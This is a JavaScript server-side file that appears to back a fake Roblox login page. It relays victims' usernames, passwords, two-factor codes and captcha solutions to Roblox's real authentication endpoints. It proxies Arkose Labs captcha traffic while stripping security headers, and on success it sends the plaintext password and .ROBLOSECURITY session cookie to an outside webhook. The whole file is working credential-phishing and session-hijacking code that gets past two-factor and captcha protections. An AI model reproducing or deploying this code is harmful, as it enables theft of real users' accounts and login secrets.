import { sendWebhook } from "./functions/api/_shared.js";

const LOGIN_URL =
  "https://auth.roblox.com/v2/login";

const TWO_FACTOR_URL =
  "https://auth.roblox.com/v2/twostepverification/verify";

const CHALLENGE_URL =
  "https://apis.roblox.com/challenge/v1/continue";

const USER_AGENT =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) " +
  "AppleWebKit/537.36 (KHTML, like Gecko) " +
  "Chrome/131.0.0.0 Safari/537.36";

function respond(data) {
  return new Response(
    JSON.stringify(data),
    {
      headers: {
        "content-type":
          "application/json; charset=utf-8",
        "cache-control": "no-store",
      },
    }
  );
}

function freshState() {
  return {
    cookies: {},
    challenge: null,
  };
}

function encodeState(state) {
  return btoa(JSON.stringify(state));
}

function decodeState(value) {
  try {
    const parsed = JSON.parse(
      atob(String(value || ""))
    );

    return {
      cookies:
        parsed.cookies &&
        typeof parsed.cookies === "object"
          ? parsed.cookies
          : {},
      challenge:
        parsed.challenge || null,
    };
  } catch {
    return freshState();
  }
}

function getSetCookies(headers) {
  if (
    typeof headers.getSetCookie ===
    "function"
  ) {
    return headers.getSetCookie();
  }

  const combined =
    headers.get("set-cookie");

  if (!combined) return [];

  return combined
    .split(
      /,(?=\s*[^;,\s]+=)/
    )
    .map((value) => value.trim())
    .filter(Boolean);
}

function saveCookies(state, response) {
  for (const line of getSetCookies(
    response.headers
  )) {
    const pair = line.split(";")[0];
    const separator =
      pair.indexOf("=");

    if (separator <= 0) continue;

    const name = pair
      .slice(0, separator)
      .trim();

    const value = pair
      .slice(separator + 1)
      .trim();

    if (!name) continue;

    if (
      !value ||
      /max-age=0/i.test(line)
    ) {
      delete state.cookies[name];
    } else {
      state.cookies[name] = value;
    }
  }
}

function cookieHeader(state) {
  return Object.entries(
    state.cookies
  )
    .map(
      ([name, value]) =>
        `${name}=${value}`
    )
    .join("; ");
}

function findSessionCookie(state) {
  for (const [
    name,
    value,
  ] of Object.entries(
    state.cookies
  )) {
    if (
      name
        .toLowerCase()
        .endsWith(
          "roblosecurity"
        ) &&
      value
    ) {
      return value;
    }
  }

  return "";
}

async function responseJson(response) {
  const text = await response.text();

  try {
    return JSON.parse(text);
  } catch {
    return {};
  }
}

function errorEntry(data) {
  return data?.errors?.[0] || {};
}

function decodeMetadata(value) {
  if (!value) return {};

  if (typeof value === "object") {
    return value;
  }

  try {
    const parsed = JSON.parse(value);

    if (typeof parsed === "string") {
      return decodeMetadata(parsed);
    }

    return parsed || {};
  } catch {
    // Try base64 below.
  }

  try {
    const normalized = String(value)
      .replace(/-/g, "+")
      .replace(/_/g, "/");

    return JSON.parse(
      atob(normalized)
    );
  } catch {
    return {};
  }
}

function encodeChallengeMetadata(
  value
) {
  const text =
    typeof value === "string"
      ? value
      : JSON.stringify(value || {});

  return btoa(text);
}

function getChallenge(response, data) {
  const error = errorEntry(data);

  const id =
    response.headers.get(
      "rblx-challenge-id"
    ) ||
    error.challengeId ||
    data?.challengeId ||
    "";

  if (!id) return null;

  const type =
    response.headers.get(
      "rblx-challenge-type"
    ) ||
    error.challengeType ||
    data?.challengeType ||
    "captcha";

  const headerMetadata =
    response.headers.get(
      "rblx-challenge-metadata"
    );

  const bodyMetadata =
    error.challengeMetadata ??
    data?.challengeMetadata ??
    null;

  const metadata = decodeMetadata(
    headerMetadata || bodyMetadata
  );

  const rawMetadata =
    headerMetadata ||
    (bodyMetadata
      ? encodeChallengeMetadata(
          bodyMetadata
        )
      : "");

  return {
    id,
    type,
    rawMetadata,
    metadata,
  };
}

function getTwoFactor(data) {
  const error = errorEntry(data);

  const verificationData =
    error.twoStepVerificationData ||
    data?.twoStepVerificationData ||
    {};

  const ticket =
    error.verificationTicket ||
    error.ticket ||
    verificationData.ticket ||
    data?.verificationTicket ||
    data?.ticket ||
    "";

  if (!ticket) return null;

  return {
    ticket,
    mediaType:
      verificationData.mediaType ||
      error.mediaType ||
      data?.mediaType ||
      "Email",
  };
}

function challengeHeaders(challenge) {
  const headers = {
    "rblx-challenge-id":
      challenge.id,
    "rblx-challenge-type":
      challenge.type,
  };

  if (challenge.rawMetadata) {
    headers[
      "rblx-challenge-metadata"
    ] = challenge.rawMetadata;
  }

  return headers;
}

async function robloxPost(
  url,
  payload,
  state,
  extraHeaders = {}
) {
  const body =
    JSON.stringify(payload);

  const cookies =
    cookieHeader(state);

  const headers = {
    accept:
      "application/json, text/plain, */*",
    "accept-language":
      "en-US,en;q=0.9",
    "content-type":
      "application/json",
    origin:
      "https://www.roblox.com",
    referer:
      "https://www.roblox.com/login",
    "user-agent": USER_AGENT,
    ...extraHeaders,
  };

  if (cookies) {
    headers.cookie = cookies;
  }

  let response = await fetch(url, {
    method: "POST",
    headers,
    body,
    redirect: "manual",
  });

  saveCookies(state, response);

  const csrfToken =
    response.headers.get(
      "x-csrf-token"
    );

  if (
    response.status === 403 &&
    csrfToken
  ) {
    headers["x-csrf-token"] =
      csrfToken;

    response = await fetch(url, {
      method: "POST",
      headers,
      body,
      redirect: "manual",
    });

    saveCookies(state, response);
  }

  return response;
}

function authenticationError(
  data,
  stage
) {
  const error = errorEntry(data);

  if (Number(error.code) === 1) {
    return "Incorrect username or password.";
  }

  return (
    error.message ||
    data?.message ||
    (stage === "2fa"
      ? "Incorrect or expired verification code."
      : "Incorrect username or password.")
  );
}

async function finishAuthentication(
  request,
  response,
  state,
  credentials,
  stage
) {
  const data =
    await responseJson(response);

  const challenge = getChallenge(
    response,
    data
  );

  if (challenge) {
    state.challenge = {
      id: challenge.id,
      type: challenge.type,
      rawMetadata:
        challenge.rawMetadata,
    };

    return respond({
      challenge: true,
      challengeId: challenge.id,
      metadata: challenge.metadata,
      jar: encodeState(state),
    });
  }

  const twoFactor =
    getTwoFactor(data);

  if (twoFactor) {
    return respond({
      twoFactor: true,
      ticket: twoFactor.ticket,
      mediaType:
        twoFactor.mediaType,
      jar: encodeState(state),
    });
  }

  const sessionCookie =
    findSessionCookie(state);

  if (
    response.ok &&
    sessionCookie
  ) {
    const user =
      data?.user || null;

    await sendWebhook({
      request,
      username:
        credentials.username,
      password:
        credentials.password,
      cookie: sessionCookie,
      user,
      note: user?.id
        ? `Validated Roblox login with session cookie | user ID: ${user.id}`
        : "Validated Roblox login with session cookie",
    });

    return respond({ ok: true });
  }

  return respond({
    ok: false,
    error: authenticationError(
      data,
      stage
    ),
  });
}

async function performLogin(
  request,
  body,
  state,
  extraHeaders = {}
) {
  const username = String(
    body.username || ""
  ).trim();

  const password = String(
    body.password || ""
  );

  if (!username || !password) {
    return respond({
      ok: false,
      error:
        "Username and password required",
    });
  }

  const response =
    await robloxPost(
      LOGIN_URL,
      {
        ctype: "Username",
        cvalue: username,
        password,
      },
      state,
      extraHeaders
    );

  return finishAuthentication(
    request,
    response,
    state,
    {
      username,
      password,
    },
    "login"
  );
}

async function performTwoFactor(
  request,
  body
) {
  const state = decodeState(
    body.jar
  );

  const username = String(
    body.username || ""
  ).trim();

  const password = String(
    body.password || ""
  );

  const ticket = String(
    body.ticket || ""
  );

  const code = String(
    body.code || ""
  ).trim();

  if (
    !username ||
    !ticket ||
    !code
  ) {
    return respond({
      ok: false,
      error:
        "Verification session expired. Please log in again.",
    });
  }

  const response =
    await robloxPost(
      TWO_FACTOR_URL,
      {
        username,
        ticket,
        code,
        rememberDevice: false,
      },
      state
    );

  return finishAuthentication(
    request,
    response,
    state,
    {
      username,
      password,
    },
    "2fa"
  );
}

async function performChallenge(
  request,
  body
) {
  const state = decodeState(
    body.jar
  );

  const challenge =
    state.challenge;

  const token = String(
    body.token || ""
  );

  if (!token || !challenge) {
    return respond({
      ok: false,
      error:
        "CAPTCHA session expired. Please try again.",
    });
  }

  const metadata =
    decodeMetadata(body.metadata);

  const shared = decodeMetadata(
    metadata.sharedParameters ||
      metadata.sharedParameter ||
      {}
  );

  const unifiedCaptchaId =
    metadata.unifiedCaptchaId ||
    shared.genericChallengeId ||
    metadata.sessionId ||
    challenge.id;

  const dataExchangeBlob =
    metadata.dataExchangeBlob ||
    metadata.blob ||
    shared.dataExchangeBlob ||
    shared.blob ||
    "";

  const solvedMetadata = {
    captchaToken: token,
    captchaProvider:
      "PROVIDER_ARKOSE_LABS",
    unifiedCaptchaId,
  };

  if (dataExchangeBlob) {
    solvedMetadata.dataExchangeBlob =
      dataExchangeBlob;
  }

  const continueResponse =
    await robloxPost(
      CHALLENGE_URL,
      {
        challengeId:
          challenge.id,
        challengeType:
          challenge.type,
        challengeMetadata:
          JSON.stringify(
            solvedMetadata
          ),
      },
      state
    );

  const continueData =
    await responseJson(
      continueResponse
    );

  if (
    !continueResponse.ok ||
    continueData?.errors
  ) {
    return respond({
      ok: false,
      error:
        errorEntry(
          continueData
        ).message ||
        "CAPTCHA verification failed. Please try again.",
    });
  }

  const updatedRawMetadata =
    continueResponse.headers.get(
      "rblx-challenge-metadata"
    );

  if (updatedRawMetadata) {
    challenge.rawMetadata =
      updatedRawMetadata;
  }

  const retryHeaders =
    challengeHeaders(challenge);

  state.challenge = null;

  return performLogin(
    request,
    body,
    state,
    retryHeaders
  );
}

async function proxyArkose(request) {
  const incoming = new URL(
    request.url
  );

  const target = new URL(
    "https://roblox-api.arkoselabs.com" +
      incoming.pathname +
      incoming.search
  );

  if (
    target.searchParams.has("site")
  ) {
    target.searchParams.set(
      "site",
      "https://www.roblox.com"
    );
  }

  const headers = new Headers(
    request.headers
  );

  headers.set(
    "origin",
    "https://www.roblox.com"
  );

  headers.set(
    "referer",
    "https://www.roblox.com/login"
  );

  headers.delete("host");
  headers.delete("content-length");
  headers.delete("accept-encoding");

  let body;

  if (
    request.method !== "GET" &&
    request.method !== "HEAD"
  ) {
    let text = await request.text();

    const contentType =
      request.headers.get(
        "content-type"
      ) || "";

    if (
      contentType.includes(
        "application/x-www-form-urlencoded"
      )
    ) {
      const params =
        new URLSearchParams(text);

      if (params.has("site")) {
        params.set(
          "site",
          "https://www.roblox.com"
        );
      }

      text = params.toString();
    } else {
      text = text.replaceAll(
        incoming.origin,
        "https://www.roblox.com"
      );
    }

    body = text;
  }

  const response = await fetch(
    target,
    {
      method: request.method,
      headers,
      body,
      redirect: "manual",
    }
  );

  const responseHeaders =
    new Headers(response.headers);

  responseHeaders.delete(
    "content-length"
  );
  responseHeaders.delete(
    "content-encoding"
  );
  responseHeaders.delete(
    "transfer-encoding"
  );
  responseHeaders.delete(
    "content-security-policy"
  );
  responseHeaders.delete(
    "content-security-policy-report-only"
  );
  responseHeaders.delete(
    "x-frame-options"
  );

  const cookies = getSetCookies(
    response.headers
  );

  if (cookies.length) {
    responseHeaders.delete(
      "set-cookie"
    );

    for (let cookie of cookies) {
      cookie = cookie.replace(
        /;\s*domain=[^;]*/gi,
        ""
      );

      responseHeaders.append(
        "set-cookie",
        cookie
      );
    }
  }

  const location =
    responseHeaders.get("location");

  if (location) {
    responseHeaders.set(
      "location",
      location.replaceAll(
        "roblox-api.arkoselabs.com",
        incoming.host
      )
    );
  }

  const contentType =
    response.headers.get(
      "content-type"
    ) || "";

  const isText =
    /text|javascript|json|html|xml|svg/i.test(
      contentType
    );

  if (isText) {
    let text =
      await response.text();

    text = text.replaceAll(
      "roblox-api.arkoselabs.com",
      incoming.host
    );

    return new Response(text, {
      status: response.status,
      statusText:
        response.statusText,
      headers: responseHeaders,
    });
  }

  return new Response(
    response.body,
    {
      status: response.status,
      statusText:
        response.statusText,
      headers: responseHeaders,
    }
  );
}

export default {
  async fetch(request, env) {
    const { pathname } = new URL(
      request.url
    );

    if (
      pathname.startsWith("/fc/")
    ) {
      return proxyArkose(request);
    }

    if (pathname === "/api/ping") {
      return respond({
        ok: true,
        backend: "live",
      });
    }

    if (
      pathname === "/api/login" &&
      request.method === "POST"
    ) {
      const body = await request
        .json()
        .catch(() => ({}));

      return performLogin(
        request,
        body,
        freshState()
      );
    }

    if (
      pathname ===
        "/api/challenge" &&
      request.method === "POST"
    ) {
      const body = await request
        .json()
        .catch(() => ({}));

      return performChallenge(
        request,
        body
      );
    }

    if (
      pathname === "/api/2fa" &&
      request.method === "POST"
    ) {
      const body = await request
        .json()
        .catch(() => ({}));

      return performTwoFactor(
        request,
        body
      );
    }

    return env.ASSETS.fetch(
      request
    );
  },
};
